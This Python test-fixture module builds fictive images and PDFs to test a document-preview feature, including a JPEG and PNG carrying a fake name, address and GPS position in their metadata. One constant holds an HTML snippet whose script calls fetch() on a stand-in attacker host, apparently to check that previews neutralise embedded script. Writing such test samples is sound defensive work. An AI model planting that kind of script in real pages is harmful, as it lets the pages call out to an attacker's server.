"""Fictive images and PDF files for the tests of the previews (spec 028): made here, never read."""

import io
from collections.abc import Sequence
from typing import Any

import pypdfium2
from PIL import Image, ImageDraw, PngImagePlugin

from app.ingestion.previews import PreviewLimits

LIMITS = PreviewLimits(
    page_max_side=1_600,
    thumbnail_max_side=320,
    max_bytes=1_048_576,
    document_max_bytes=104_857_600,
    max_source_pixels=100_000_000,
    timeout_seconds=120,
)
SCRIPT = b"<html><script>fetch('https://attaquant.example')</script></html>"
SECRET = "Carole Petit, 12 rue Fictive"


def picture(size: tuple[int, int] = (400, 200), mode: str = "RGB") -> Image.Image:
    """Its left half is red, the other one is blue."""
    image = Image.new("RGB", size, "blue")
    ImageDraw.Draw(image).rectangle((0, 0, size[0] // 2 - 1, size[1]), fill="red")
    return image.convert(mode)


def encoded(image: Image.Image, form: str, **options: Any) -> bytes:
    out = io.BytesIO()
    image.save(out, form, **options)
    return out.getvalue()


def png(size: tuple[int, int] = (400, 200)) -> bytes:
    return encoded(picture(size), "PNG")


def jpeg(size: tuple[int, int] = (400, 200)) -> bytes:
    return encoded(picture(size), "JPEG", quality=95)


def tiff(sizes: Sequence[tuple[int, int]] = ((400, 200), (200, 400))) -> bytes:
    first, *others = [picture(size) for size in sizes]
    return encoded(first, "TIFF", save_all=True, append_images=others)


def pdf(pages: int = 3) -> bytes:
    document = pypdfium2.PdfDocument.new()
    for _ in range(pages):
        document.new_page(595, 842)
    out = io.BytesIO()
    document.save(out)
    document.close()
    return out.getvalue()


def talkative_jpeg() -> bytes:
    """Held turned (orientation 6), with a position, an author, a comment and a profile."""
    exif = Image.Exif()
    exif[0x0112] = 6
    exif[0x013B] = SECRET
    exif.get_ifd(0x8825).update({1: "N", 2: (48.0, 51.0, 24.0)})
    profile = b"ICC-" + SECRET.encode()
    return encoded(
        picture(), "JPEG", quality=95, exif=exif, comment=SECRET.encode(), icc_profile=profile
    )


def animated_png() -> bytes:
    info = PngImagePlugin.PngInfo()
    info.add_text("Author", SECRET)
    frames = [picture(), Image.new("RGB", (400, 200), "green")]
    return encoded(frames[0], "PNG", save_all=True, append_images=frames[1:], pnginfo=info)
